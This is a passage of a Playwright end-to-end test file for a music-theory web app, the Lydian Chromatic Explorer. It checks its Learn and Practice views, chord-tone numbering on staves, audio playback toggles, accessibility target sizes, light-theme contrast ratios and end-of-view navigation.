  await page.waitForFunction(() => document.querySelector('#learn-home-away .learn-play')?.getAttribute('aria-pressed') === 'true');
  await page.locator('#learn-vertical .learn-play').click();
  await page.waitForFunction(() => document.querySelector('#learn-vertical .learn-play')?.getAttribute('aria-pressed') === 'true');
  assert.equal(await page.locator('.learn-play[aria-pressed="true"]').count(), 1);
  await page.locator('#learn-vertical .learn-stop').click();
  await page.waitForFunction(() => document.querySelectorAll('.learn-play[aria-pressed="true"]').length === 0);
  await page.close();
});

// ---------- Learn: How to use it ----------

test('Learn: How to use it shows eight cards, each with steps, an example and a Try button', async () => {
  const { page, problems } = await open('/#learn');
  const cards = page.locator('#learn-purpose article.howto-card');
  assert.equal(await cards.count(), 8);
  assert.equal(await page.locator('#learn-purpose h3', { hasText: 'How to use it' }).count(), 1);
  const first = page.locator('#howto-vamp');
  assert.ok((await first.locator('.howto-when').textContent()).length > 10);
  assert.ok(await first.locator('ol.howto-how li').count() >= 2);
  assert.ok(await first.locator('.howto-idea').count() >= 1);
  assert.equal((await first.locator('.howto-try').textContent()).trim(), 'Try D–7 in Practice');
  assert.equal(await page.locator('#howto-minor-seven .howto-differ').count(), 1);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: a card’s Try button loads its chord into Practice and goes there', async () => {
  const { page } = await open('/#learn');
  await page.click('#howto-minor-seven .howto-try');
  // The address changes first; the view switches on the hashchange event after it.
  await page.waitForFunction(() => location.hash === '#practice' && !document.getElementById('view-practice').hidden
    && document.activeElement?.id === 'h-practice');
  assert.equal(await page.inputValue('#chord-text'), 'Cm7');
  await page.waitForFunction(() => /E♭/.test(document.getElementById('tonic').textContent));
  await page.close();
});

test('Learn: How to use it fits a 390 px screen without sideways scrolling', async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 800 } });
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#howto-ear');
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 390));
  await page.close();
});

test('Learn: Try while a voicing plays in Practice moves that one sound to the new chord, never a second', async () => {
  const { page } = await open();
  await row(page, 'Drop 2').locator('button').click();
  await playing(page);
  await page.click('#tab-learn');
  await page.click('#howto-minor-seven .howto-try');
  await page.waitForFunction(() => /Drop 2 of C–7/.test(document.getElementById('now-playing').textContent));
  const owners = await page.evaluate(async () => {
    const { app } = await import('/js/main.js');
    return { owner: app.transport.current()?.owner, voicingId: app.transport.current()?.voicingId };
  });
  assert.equal(owners.voicingId, 'drop2');
  await page.click('#stop');
  await page.close();
});

// ---------- Practice: Start here and plain meanings ----------

test('Practice: Start here lists three steps in order, under the intro', async () => {
  const { page } = await open();
  const steps = (await page.locator('#start-here li').allTextContents()).map((t) => t.replace(/\s+/g, ' ').trim());
  assert.equal(steps.length, 3);
  assert.match(steps[0], /^Pick or type a chord\.$/);
  assert.match(steps[1], /^Under Sound settings, set Drone on to Lydian tonic, then press Drone to hear its home\.$/);
  assert.match(steps[2], /^Press a scale’s ▶︎? ?Play button, top row first\.$/);
  assert.equal(await page.evaluate(() => document.querySelector('#view-practice .lede').nextElementSibling.contains(document.getElementById('start-here'))), true);
  await page.close();
});

test('Practice: each What’s this? opens and closes its plain meaning with Enter and Space', async () => {
  const { page, problems } = await open();
  const buttons = page.locator('#view-practice button.whats-this');
  assert.equal(await buttons.count(), 3);
  for (let i = 0; i < 3; i += 1) {
    const b = buttons.nth(i);
    const panel = page.locator(`#${await b.getAttribute('aria-controls')}`);
    assert.equal(await b.getAttribute('aria-expanded'), 'false');
    assert.equal(await panel.isVisible(), false);
    assert.match(await b.evaluate((el) => el.textContent.replace(/\s+/g, ' ')), /What’s this\? \S/);
    const box = await b.boundingBox();
    assert.ok(box.height >= 44 && box.width >= 44, `44 px target (${box.width}×${box.height})`);
    await b.focus();
    await page.keyboard.press('Enter');
    assert.equal(await b.getAttribute('aria-expanded'), 'true');
    assert.equal(await panel.isVisible(), true);
    assert.ok((await panel.textContent()).length > 40);
    assert.equal(await panel.locator('a', { hasText: 'More in Reference' }).count(), 1);
    await page.keyboard.press('Space');
    assert.equal(await b.getAttribute('aria-expanded'), 'false');
    assert.equal(await panel.isVisible(), false);
  }
  assert.deepEqual(problems, []);
  await page.close();
});

test('Practice: an open What’s this? stays open when the chord changes', async () => {
  const { page } = await open();
  const b = page.locator('#view-practice button.whats-this').first();
  await b.click();
  await enterChord(page, 'G7');
  assert.equal(await b.getAttribute('aria-expanded'), 'true');
  assert.equal(await page.locator(`#${await b.getAttribute('aria-controls')}`).isVisible(), true);
  await page.close();
});

test('Practice: Start here and the meanings fit a 390 px screen', async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 800 } });
  await page.goto(server.url + '/');
  await page.waitForFunction(() => document.getElementById('tonic')?.textContent.length > 0);
  for (const b of await page.locator('#view-practice button.whats-this').all()) if (await b.isVisible()) await b.click();
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 390));
  await page.close();
});

test('Practice: following Start here step 2 drones the Lydian tonic, not the bass', async () => {
  const { page } = await open();
  assert.match(await page.locator('#start-here li').nth(1).textContent(), /Drone on.*Lydian tonic/);
  await enterChord(page, 'Dm7');
  await page.selectOption('#drone-on', 'tonic');
  await page.click('#drone');
  await page.waitForFunction(async () => /^Drone on F,/.test((await import('/js/main.js')).app.transport.current()?.label ?? ''));
  await page.click('#stop');
  await page.close();
});

test('Learn: pressing a playing example’s Play again stops it, like Practice’s toggles', async () => {
  const { page } = await open('/#learn');
  const play = page.locator('#learn-home-away .learn-play');
  await play.click();
  await page.waitForFunction(() => document.querySelector('#learn-home-away .learn-play')?.getAttribute('aria-pressed') === 'true');
  await play.click();
  await page.waitForFunction(() => document.querySelector('#learn-home-away .learn-play')?.getAttribute('aria-pressed') === 'false');
  assert.equal(await page.evaluate(async () => (await import('/js/main.js')).app.transport.current()), null);
  await page.close();
});

// ---------- Learn: Exercises ----------

test('Learn: Exercises shows five drills, each with a goal, steps, what to listen for and a Try', async () => {
  const { page, problems } = await open('/#learn');
  const drills = page.locator('#learn-exercises article.exercise');
  assert.equal(await drills.count(), 5);
  assert.deepEqual(await drills.evaluateAll((els) => els.map((e) => e.id)),
    ['ex-drone-ladder', 'ex-scale-walk', 'ex-one-sound-251', 'ex-guide-tones', 'ex-voicing-into']);
  for (const id of ['ex-scale-walk', 'ex-guide-tones']) {
    const d = page.locator(`#${id}`);
    assert.equal(await d.locator('h3').count(), 1, id);
    assert.ok((await d.locator('.exercise-goal').textContent()).startsWith('Goal:'), id);
    assert.ok(await d.locator('ol.exercise-steps li').count() >= 3, id);
    assert.ok((await d.locator('.exercise-listen').textContent()).startsWith('Listen for:'), id);
    assert.equal(await d.locator('.learn-example').count(), 1, id);
  }
  assert.equal((await page.locator('#ex-guide-tones .exercise-try').textContent()).trim(), 'Try G7 in Practice');
  assert.equal((await page.locator('#ex-drone-ladder .exercise-try').textContent()).trim(), 'Open Gravity');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: an exercise’s Try loads its chord into Practice; the Gravity drill opens Gravity', async () => {
  const { page } = await open('/#learn');
  await page.click('#ex-voicing-into .exercise-try');
  await page.waitForFunction(() => location.hash === '#practice' && !document.getElementById('view-practice').hidden
    && document.activeElement?.id === 'h-practice');
  assert.equal(await page.inputValue('#chord-text'), 'G7');
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#ex-drone-ladder');
  await page.click('#ex-drone-ladder .exercise-try');
  await page.waitForFunction(() => location.hash === '#gravity' && !document.getElementById('view-gravity').hidden);
  await page.close();
});

test('Learn: Exercises fit a 390 px screen without sideways scrolling', async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 800 } });
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#ex-voicing-into');
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 390));
  await page.close();
});

// ---------- Learn: Tension and release ----------

test('Learn: Tension and release shows seven sections; each example plays and draws its staff', async () => {
  const { page, problems } = await open('/#learn');
  const secs = page.locator('#learn-tension section.learn-section');
  assert.equal(await secs.count(), 7);
  const pedal = page.locator('#learn-pedal-point');
  assert.ok(await pedal.locator('.learn-ideas li').count() >= 2);
  assert.ok(await pedal.locator('.learn-staff:not([hidden]) svg').count() === 1);
  await pedal.locator('.learn-play').click();
  await page.waitForFunction(() => document.querySelector('#learn-pedal-point .learn-example [aria-pressed="true"]'));
  assert.deepEqual(problems, []);
  await page.close();
});

// ---------- Learn: voice-leading rules ----------

test('Learn: voice-leading rules sit side by side, Both above, Jazz and Classical in columns, Planing below', async () => {
  const { page, problems } = await open('/#learn');
  const box = page.locator('#learn-rules');
  assert.deepEqual(await box.locator('h4').allTextContents(), ['Both traditions', 'Jazz', 'Classical', 'Planing']);
  assert.equal(await box.locator('article.vl-rule').count(), 7);
  assert.equal(await box.locator('.vl-col-jazz article.vl-rule').count(), 2);
  assert.equal(await box.locator('.vl-col-classical article.vl-rule').count(), 3);
  // Voice-leading staves always show, whatever Show notation says.
  const par = page.locator('#vl-parallels');
  assert.equal(await par.locator('.learn-staff:not([hidden]) svg').count(), 2);
  assert.match(await par.locator('.vl-fault').textContent(), /parallel fifths.*parallel octaves/);
  assert.match(await par.locator('.learn-staff').first().getAttribute('aria-label'), /parallel fifths/);
  // The rootless rule also shows the same ii–V–I with the roots in the bass.
  const rootless = page.locator('#vl-rootless');
  assert.equal(await rootless.locator('.learn-staff:not([hidden]) svg').count(), 2);
  assert.match(await rootless.locator('h6').nth(1).textContent(), /D–9.*G13.*CΔ13/);
  assert.match(await rootless.locator('h6').nth(0).textContent(), /D–9.*G13.*CΔ9/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: every voice-leading rule example plays at a real tempo, with no audio errors', async () => {
  const { page, problems } = await open('/#learn');
  const plays = page.locator('#learn-rules .learn-play');
  const n = await plays.count();
  assert.ok(n >= 12);
  for (let i = 0; i < n; i++) {
    await plays.nth(i).click();
    await page.waitForFunction((k) => document.querySelectorAll('#learn-rules .learn-play')[k].getAttribute('aria-pressed') === 'true', i);
    const bpm = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current()?.bpm);
    assert.ok(Number.isFinite(bpm) && bpm > 0, `example ${i}: bpm ${bpm}`);
    await page.locator('#learn-rules .learn-stop').nth(i).click();
  }
  await page.waitForTimeout(300);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: a rule’s before and after each play, one at a time', async () => {
  const { page } = await open('/#learn');
  const plays = page.locator('#vl-parallels .learn-play');
  await plays.nth(0).click();
  await page.waitForFunction(() => document.querySelectorAll('#vl-parallels .learn-play[aria-pressed="true"]').length === 1);
  await plays.nth(1).click();
  await page.waitForFunction(() => {
    const p = [...document.querySelectorAll('#vl-parallels .learn-play')].map((b) => b.getAttribute('aria-pressed'));
    return p[0] === 'false' && p[1] === 'true';
  });
  await page.close();
});

test('Learn: the rules fit a 320 px screen without sideways scrolling', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 800 } });
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#vl-planing');
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 320));
  await page.close();
});

test('Practice: each way into the next chord links to its rule in Learn, which takes focus', async () => {
  const { page } = await open('/#practice');
  await page.fill('#next-chord', 'C7');
  await page.press('#next-chord', 'Enter');
  await page.waitForSelector('#leads li');
  const links = page.locator('#leads a.lead-rule');
  assert.equal(await links.count(), 2);
  assert.match(await links.first().textContent(), /Read the rule in Learn/);
  assert.ok((await links.first().boundingBox()).height >= 44, 'a 44 px target');
  // WCAG 2.5.3: the accessible name contains the visible words.
  const name = await links.first().getAttribute('aria-label');
  assert.ok(name === null || name.startsWith('Read the rule in Learn'), name);
  await links.nth(1).click();
  await page.waitForFunction(() => location.hash === '#learn' && !document.getElementById('view-learn').hidden
    && document.activeElement?.id === 'vl-h-planing');
  await page.close();
});

test('Learn: voice-leading staves number each note by its place in its own chord; the gravity stop shows weight balls', async () => {
  const { page } = await open('/#learn');
  // Tendency tones, after: G7 is G2 G3 F4 B4, so 1 1 7 3; C is C2 G3 E4 C5, so 1 5 3 1.
  const staff = page.locator('#vl-tendency-tones .learn-staff').nth(1);
  const label = await staff.locator('svg').getAttribute('aria-label');
  assert.match(label, /G2 chord tone 1/);
  assert.match(label, /F4 chord tone 7/);
  assert.match(label, /B4 chord tone 3/);
  const numbers = await staff.locator('text.staff-rank').allTextContents();
  assert.deepEqual(numbers, ['1', '1', '7', '3', '1', '5', '3', '1']);
  // The chapter says what the numbers mean.
  assert.match(await page.locator('#learn-numbers').textContent(), /1 is the root/);
  // The bass stop in the same chapter counts chord tones too.
  assert.match(await page.locator('#learn-voice-leading-bass .learn-staff svg').getAttribute('aria-label'), /chord tone/);
  // Learn numbers chord tones everywhere, except the one stop that teaches ranks.
  assert.match(await page.locator('#learn-horizontal .learn-staff svg').first().getAttribute('aria-label'), /chord tone \d/);
  assert.match(await page.locator('#learn-gravity-distance .learn-staff svg').getAttribute('aria-label'), /rank \d/);
  assert.doesNotMatch(await page.locator('#learn-gravity-distance .learn-staff svg').getAttribute('aria-label'), /chord tone/);
  assert.match(await page.locator('#learn-gravity-distance .staff-numbers').textContent(), /show gravity, not chord tones: the heavier the ball, the closer to home/);
  await page.close();
});

// Chord-tone numbers per chord, in staff order, from a staff's label.
const chordToneNumbers = (label) => label.split(/Chord \d+, /).slice(1).map((c) => [...c.matchAll(/chord tone (\d+)/g)].map((m) => m[1]));

test('Learn: the suspension staff numbers G7sus4 as 1, 4, 5, 7, 1 and G7 as 1, 3, 5, 7, 1 (David, 2026-12-14)', async () => {
  const { page } = await open('/#learn');
  const label = await page.locator('#learn-suspension .learn-staff svg').getAttribute('aria-label');
  const [, sus, dom] = chordToneNumbers(label);
  assert.deepEqual(sus, ['1', '4', '5', '7', '1']);
  assert.deepEqual(dom, ['1', '3', '5', '7', '1']);
  // The top of Learn says what the numbers mean.
  assert.match(await page.locator('#learn-numbers').textContent(), /place in its own chord/);
  await page.close();
});

test('Learn: every staff note has a chord-tone number that belongs to its chord', async () => {
  const { page } = await open('/#learn');
  const labels = await page.locator('#view-learn .learn-staff svg').evaluateAll((svgs) => svgs
    .filter((s) => !s.closest('#learn-gravity-distance')).map((s) => s.getAttribute('aria-label')));
  for (const label of labels) assert.doesNotMatch(label, /rank \d/, label.slice(0, 80));
  const allowed = /^((sharp|flat) (5|9|11|13)|1|2|3|4|5|6|7|9|11|13)$/;
  let counted = 0;
  for (const label of labels) {
    for (const n of label.matchAll(/chord tone ([^.,]+)[.,]/g)) { assert.match(n[1], allowed, `${n[1]} in ${label}`); counted += 1; }
  }
  // Altered tones say so: G♯ in CΔ7♯5 is the ♯5, F♯ in C7♯11 the ♯11.
  const io = await page.locator('#learn-ingoing-outgoing .learn-staff svg').getAttribute('aria-label');
  assert.match(io, /G sharp 4 chord tone sharp 5/);
  assert.match(io, /F sharp 4 chord tone sharp 11/);
  const texts = await page.locator('#learn-ingoing-outgoing .learn-staff svg text').allTextContents();
  assert.equal(texts.filter((t) => t === '♯5').length, 1);
  assert.equal(texts.filter((t) => t === '♯11').length, 1);
  assert.ok(counted > 100, `${counted} numbered notes`);
  await page.close();
});

test('Learn: the rootless rule plays without the root by default, with a switch to add it (David, 2026-12-14)', async () => {
  const { page, problems } = await open('/#learn');
  const rule = page.locator('#vl-rootless');
  const toggle = rule.locator('.vl-root-toggle');
  assert.equal(await toggle.getAttribute('aria-pressed'), 'false');
  assert.match(await toggle.textContent(), /root/i);
  // Rootless: no bass note on the staff, none in what plays.
  const firstLabel = () => rule.locator('.learn-staff svg').first().getAttribute('aria-label');
  assert.doesNotMatch(await firstLabel(), /D2/);
  const played = async () => {
    await rule.locator('.learn-play').first().click();
    await page.waitForFunction(() => document.querySelector('#vl-rootless .learn-play[aria-pressed="true"]'));
    const steps = await page.evaluate(async () => (await import('/js/main.js')).app.transport.current().steps);
    await rule.locator('.learn-stop').first().click();
    return steps;
  };
  assert.deepEqual((await played())[0], [53, 57, 60, 64]);
  // With the root: the bass plays the root, and the staff shows it.
  await toggle.click();
  assert.equal(await toggle.getAttribute('aria-pressed'), 'true');
  assert.match(await firstLabel(), /D2 chord tone 1/);
  assert.deepEqual((await played())[0], [38, 53, 57, 60, 64]);
  // The switch covers both examples in the rule.
  assert.match(await rule.locator('.learn-staff svg').nth(1).getAttribute('aria-label'), /C2 chord tone 1/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: staff numbers never overlap, even three-character ones like ♯11', async () => {
  const { page } = await open('/#learn');
  const clashes = await page.$$eval('#view-learn .learn-staff svg', (svgs) => {
    const out = [];
    for (const svg of svgs) {
      const boxes = [...svg.querySelectorAll('text.staff-rank, .staff-glyph:not(.staff-clef), text.staff-symbol')].map((t) => ({ t: t.textContent, r: t.getBoundingClientRect() }));
      for (let i = 0; i < boxes.length; i++) for (let j = i + 1; j < boxes.length; j++) {
        const a = boxes[i].r; const b = boxes[j].r;
        const ix = Math.min(a.right, b.right) - Math.max(a.left, b.left);
        const iy = Math.min(a.bottom, b.bottom) - Math.max(a.top, b.top);
        if (ix > 1 && iy > 1 && (/\d/.test(boxes[i].t) || /\d/.test(boxes[j].t))) out.push(`${boxes[i].t} × ${boxes[j].t}`);
      }
    }
    return out;
  });
  assert.deepEqual(clashes, []);
  await page.close();
});

// ---------- Header and audit (David, 2026-12-14) ----------

test('the header name and its mark are large enough to lead the page', async () => {
  const { page, problems } = await open();
  const size = (sel) => page.locator(sel).evaluate((e) => ({ font: parseFloat(getComputedStyle(e).fontSize), w: e.getBoundingClientRect().width, h: e.getBoundingClientRect().height }));
  const name = await size('.brand-name');
  assert.ok(name.font >= 24, `name ${name.font}px`);
  const mark = await size('.brand-mark');
  assert.ok(mark.w >= 32 && mark.h >= 32, `mark ${mark.w}x${mark.h}`);
  assert.ok((await size('.brand-by')).font >= 16);
  // The mark is a drawing with no name of its own; the words name the app.
  assert.equal(await page.getAttribute('.brand-mark', 'aria-hidden'), 'true');
  assert.equal((await page.textContent('.brand-name')).trim(), 'Lydian Chromatic Explorer');
  assert.deepEqual(problems, []);
  await page.close();
});

test('on a phone the header takes two rows: name and theme switch, then the tabs', async () => {
  for (const width of [390, 320]) {
    const page = await browser.newPage({ viewport: { width, height: 800 } });
    await page.goto(server.url + '/');
    await page.waitForSelector('.brand-name');
    const box = (sel) => page.locator(sel).boundingBox();
    const [brand, theme, tabs] = [await box('.brand'), await box('#themeToggle'), await box('.tabs')];
    assert.ok(theme.y < brand.y + brand.height, `${width}: theme switch on the name's row`);
    assert.ok(tabs.y >= brand.y + brand.height - 1, `${width}: tabs below`);
    assert.ok(theme.x + theme.width <= width, `${width}: switch on screen`);
    assert.ok(await page.evaluate(() => document.documentElement.scrollWidth) <= width);
    const header = await box('.app-header');
    assert.ok(header.height <= 190, `${width}: header ${header.height}px tall`);
    await page.close();
  }
});

test('the Hold the drone checkbox is at least 24 px (WCAG 2.5.8)', async () => {
  const { page } = await open();
  await page.locator('#sound-settings summary, details.sound summary').first().click().catch(() => {});
  const r = await page.locator('#hold-tonic').evaluate((e) => ({ w: parseFloat(getComputedStyle(e).width), h: parseFloat(getComputedStyle(e).height) }));
  assert.ok(r.w >= 24 && r.h >= 24, JSON.stringify(r));
  await page.close();
});

// ---------- Notation size and chord names (David, 2026-12-14) ----------

test('staves draw 25% larger, chord names render at 18 px semibold, centred over their own notes', async () => {
  const page = await browser.newPage({ viewport: { width: 1280, height: 900 } });
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#learn-voice-leading-bass .learn-staff svg');
  const r = await page.locator('#learn-voice-leading-bass .learn-staff svg').evaluate((svg) => {
    const scale = svg.getBoundingClientRect().width / svg.viewBox.baseVal.width;
    const blocks = [...svg.querySelectorAll('g.staff-chord')].map((g) => {
      const sym = g.querySelector('text.staff-symbol');
      const heads = [...g.querySelectorAll('text.staff-head')].map((t) => t.getBoundingClientRect());
      const s = sym.getBoundingClientRect();
      const left = Math.min(...heads.map((h) => h.left)); const right = Math.max(...heads.map((h) => h.right));
      return { symbol: sym.textContent, off: (s.left + s.right) / 2 - (left + right) / 2, l: s.left, r: s.right };
    });
    const cs = getComputedStyle(svg.querySelector('text.staff-symbol'));
    return { scale, px: parseFloat(cs.fontSize) * scale, weight: cs.fontWeight, blocks };
  });
  assert.ok(Math.abs(r.scale - 1.25) < 0.01, `scale ${r.scale}`);
  assert.ok(Math.abs(r.px - 18) < 0.5, `chord names ${r.px}px`);
  assert.equal(r.weight, '600');
  assert.equal(r.blocks.length, 9);
  for (const b of r.blocks) assert.ok(Math.abs(b.off) <= 3, `${b.symbol} is ${b.off.toFixed(1)}px off its notes`);
  for (let i = 1; i < r.blocks.length; i++) assert.ok(r.blocks[i].l >= r.blocks[i - 1].r + 4, `${r.blocks[i - 1].symbol} and ${r.blocks[i].symbol} touch`);
  await page.close();
});

// ---------- Light theme: clay on ivory, raised tonic tile (David, 2026-12-14) ----------

// Colour helpers that run in the page: resolve any CSS colour through a canvas.
const COLOUR_KIT = `
  const ctx = document.createElement('canvas').getContext('2d');
  window.__rgb = (c) => { ctx.clearRect(0, 0, 1, 1); ctx.fillStyle = '#000'; ctx.fillStyle = c; ctx.fillRect(0, 0, 1, 1); return [...ctx.getImageData(0, 0, 1, 1).data]; };
  const lum = ([r, g, b]) => [r, g, b].map((v) => { v /= 255; return v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; }).reduce((s, v, i) => s + v * [0.2126, 0.7152, 0.0722][i], 0);
  window.__ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return (x + 0.05) / (y + 0.05); };
  // The first opaque background behind an element (cards and the page are solid colours).
  window.__behind = (el) => { for (let n = el; n; n = n.parentElement) { const c = __rgb(getComputedStyle(n).backgroundColor); if (getComputedStyle(n).backgroundColor !== 'rgba(0, 0, 0, 0)' && c[3] === 255) return c; } return __rgb(getComputedStyle(document.body).backgroundColor); };
`;

// Switches theme with the header button, as a person would.
async function setTheme(page, theme) {
  if (await page.evaluate(() => document.documentElement.getAttribute('data-theme')) !== theme) await page.click('#themeToggle');
  await page.waitForFunction((t) => document.documentElement.getAttribute('data-theme') === t, theme);
}

async function lightPage(path = '/') {
  const { page, problems } = await open(path);
  await setTheme(page, 'light');
  await page.evaluate(COLOUR_KIT);
  return { page, problems };
}

test('light theme: ivory page, white cards, deep clay accent at 5:1 or better (David, 2026-12-14)', async () => {
  const { page, problems } = await lightPage();
  await enterChord(page, 'Dm7');
  const r = await page.evaluate(() => {
    const root = getComputedStyle(document.documentElement);
    const accent = __rgb(root.getPropertyValue('--amber').trim());
    const tonic = document.getElementById('tonic');
    return {
      page: __rgb(getComputedStyle(document.body).backgroundColor).slice(0, 3),
      card: __rgb(getComputedStyle(tonic.closest('.card')).backgroundColor).slice(0, 3),
      accent: accent.slice(0, 3),
      tonic: __rgb(getComputedStyle(tonic).color).slice(0, 3),
      onPage: __ratio(accent, __rgb(root.getPropertyValue('--bg').trim())),
      onTile: __ratio(accent, __behind(tonic)),
    };
  });
  assert.deepEqual(r.page, [250, 249, 245], 'ivory page #faf9f5');
  assert.deepEqual(r.card, [255, 255, 255], 'white cards');
  assert.deepEqual(r.accent, [158, 74, 48], 'deep clay #9e4a30');
  assert.deepEqual(r.tonic, r.accent);
  assert.ok(r.onPage >= 5 && r.onTile >= 5, `clay ${r.onPage.toFixed(2)}:1 on the page, ${r.onTile.toFixed(2)}:1 on its tile`);
  assert.deepEqual(problems, []);
  await page.close();
});

test('the Lydian tonic letter sits on a raised, bordered tile in both themes (David, 2026-12-14)', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Dm7');
  await page.evaluate(COLOUR_KIT);
  for (const theme of ['dark', 'light']) {
    await setTheme(page, theme);
    const t = await page.evaluate(() => {
      const el = document.getElementById('tonic');
      const cs = getComputedStyle(el);
      return {
        width: cs.borderTopWidth, style: cs.borderTopStyle, shadow: cs.boxShadow,
        border: __rgb(cs.borderTopColor).slice(0, 3), accent: __rgb(cs.color).slice(0, 3),
        borderVsCard: __ratio(__rgb(cs.borderTopColor), __behind(el.parentElement)),
      };
    });
    assert.equal(t.width, '2px', theme);
    assert.equal(t.style, 'solid', theme);
    assert.deepEqual(t.border, t.accent, `${theme}: the border is the accent`);
    assert.notEqual(t.shadow, 'none', `${theme}: the tile has depth`);
    assert.ok(t.borderVsCard >= 3, `${theme}: border ${t.borderVsCard.toFixed(2)}:1 against its card (WCAG 1.4.11)`);
  }
  assert.deepEqual(problems, []);
  await page.close();
});

test('light theme: every visible line of text on Practice and Learn reads at 5:1 or better', async () => {
  for (const path of ['/#practice', '/#learn']) {
    const { page, problems } = await lightPage(path);
    if (path === '/#practice') await enterChord(page, 'Dm7');
    const low = await page.evaluate(() => {
      const view = document.querySelector('.view:not([hidden])') || document.body;
      const out = [];
      for (const el of [view, ...document.querySelectorAll('header, .view:not([hidden]) *')]) {
        if (![...el.childNodes].some((n) => n.nodeType === 3 && n.textContent.trim())) continue;
        const cs = getComputedStyle(el);
        const box = el.getBoundingClientRect();
        if (!box.width || !box.height || cs.visibility === 'hidden' || el.closest('[hidden], .visually-hidden, svg')) continue;
        const fg = __rgb(cs.color);
        if (fg[3] < 255) continue; // translucent text is checked by eye
        const ratio = __ratio(fg, __behind(el));
        if (ratio < 5) out.push(`${el.tagName.toLowerCase()}.${el.className} "${el.textContent.trim().slice(0, 30)}" ${ratio.toFixed(2)}:1`);
      }
      return out;
    });
    assert.deepEqual(low, [], `${path}: text under 5:1`);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

// ---------- Easy navigation: a strong rule (David, 2026-12-14) ----------

const VIEW_IDS = ['practice', 'gravity', 'learn', 'reference'];

test('every view ends with Back to top and links to the other views, each at least 44 px tall', async () => {
  for (const view of VIEW_IDS) {
    const { page, problems } = await open(`/#${view}`);
    const end = page.locator(`#view-${view} nav.view-end`);
    assert.equal(await end.count(), 1, `${view}: one end-of-page nav`);
    const links = await end.locator('a').evaluateAll((as) => as.map((a) => a.getAttribute('href')));
    assert.deepEqual(links.sort(), VIEW_IDS.filter((v) => v !== view).map((v) => `#${v}`).sort(), `${view}: links to the other three views`);
    const heights = await end.locator('a, button').evaluateAll((els) => els.map((e) => e.getBoundingClientRect().height));
    assert.ok(heights.length === 4 && heights.every((h) => h >= 44), `${view}: targets ${heights.join(', ')}`);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('Back to top returns to the top of the view and puts focus on its heading', async () => {
  const { page, problems } = await open('/#learn');
  const btn = page.locator('#view-learn nav.view-end .to-top');
  await btn.scrollIntoViewIfNeeded();
  assert.ok(await page.evaluate(() => scrollY) > 500, 'scrolled down first');
  await btn.click();
  await page.waitForFunction(() => scrollY < 5);
  assert.equal(await page.evaluate(() => document.activeElement.id), 'h-learn');
  assert.deepEqual(problems, []);
  await page.close();
});

test('an end-of-view link opens that view at its heading', async () => {
  const { page, problems } = await open('/#reference');
  await page.locator('#view-reference nav.view-end a[href="#practice"]').click();
  await page.waitForFunction(() => document.activeElement?.id === 'h-practice');
  assert.equal(await page.locator('#view-practice').isVisible(), true);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: every chapter ends with Back to contents, which focuses the chapter list', async () => {
  const { page, problems } = await open('/#learn');
  const chapters = page.locator('#view-learn section.learn-chapter');
  const n = await chapters.count();
  assert.ok(n >= 4);
  assert.equal(await page.locator('#view-learn section.learn-chapter > .to-contents').count(), n, 'one per chapter');
  await page.locator('#view-learn section.learn-chapter > .to-contents').last().click();
  await page.waitForFunction(() => document.activeElement?.closest('.learn-contents'));
  const h = await page.locator('#view-learn section.learn-chapter > .to-contents').first().evaluate((e) => e.getBoundingClientRect().height);
  assert.ok(h >= 44, `target ${h}px`);
  assert.deepEqual(problems, []);
  await page.close();
});

test('the menu stays on screen while scrolling, on desktop and phone', async () => {
  for (const width of [1280, 390]) {
    const { page, problems } = await open('/#learn');
    await page.setViewportSize({ width, height: 800 });
    await page.evaluate(() => scrollTo(0, 3000));
    const top = await page.locator('.app-header .tabs').evaluate((e) => e.getBoundingClientRect().top);
    assert.ok(top >= 0 && top < 200, `${width}: tabs at ${top}`);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

// ---------- Polish from the reviews (2026-12-16) ----------

test('Learn: Try buttons name the chord the way the app shows it (D–7, not Dm7)', async () => {
  const { page, problems } = await open('/#learn');
  const labels = await page.locator('#view-learn .howto-try, #view-learn button').evaluateAll((bs) => bs.map((b) => b.textContent.trim()).filter((t) => /^Try .+ in Practice$/.test(t)));
  assert.ok(labels.length >= 8, `found ${labels.length}`);
  assert.deepEqual(labels.filter((t) => /maj7|m7|Dm|Cm/.test(t)), [], 'no typed-style names');
  assert.ok(labels.includes('Try D–7 in Practice') && labels.includes('Try CΔ7 in Practice'), labels.join(' | '));
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: a section’s Try it link loads that section’s chord into Practice', async () => {
  const { page, problems } = await open('/#learn');
  const link = page.locator('#learn-ingoing-outgoing .learn-foot a').filter({ hasText: /in Practice/ });
  const text = await link.textContent();
  assert.match(text, /^Try CΔ7 in Practice$/, text);
  await link.click();
  await page.waitForFunction(() => !document.getElementById('view-practice').hidden);
  await page.waitForFunction(() => /CΔ7/.test(document.getElementById('chord-name').textContent));
  assert.deepEqual(problems, []);
  await page.close();
});

test('Learn: a staff box is a Tab stop only when it has something to scroll', async () => {
  for (const width of [1280, 390]) {
    const { page, problems } = await open('/#learn');
    await page.setViewportSize({ width, height: 900 });
    await page.waitForTimeout(150);
    const boxes = await page.locator('#view-learn .learn-staff').evaluateAll((bs) => bs.filter((b) => !b.hidden && b.offsetParent).map((b) => ({
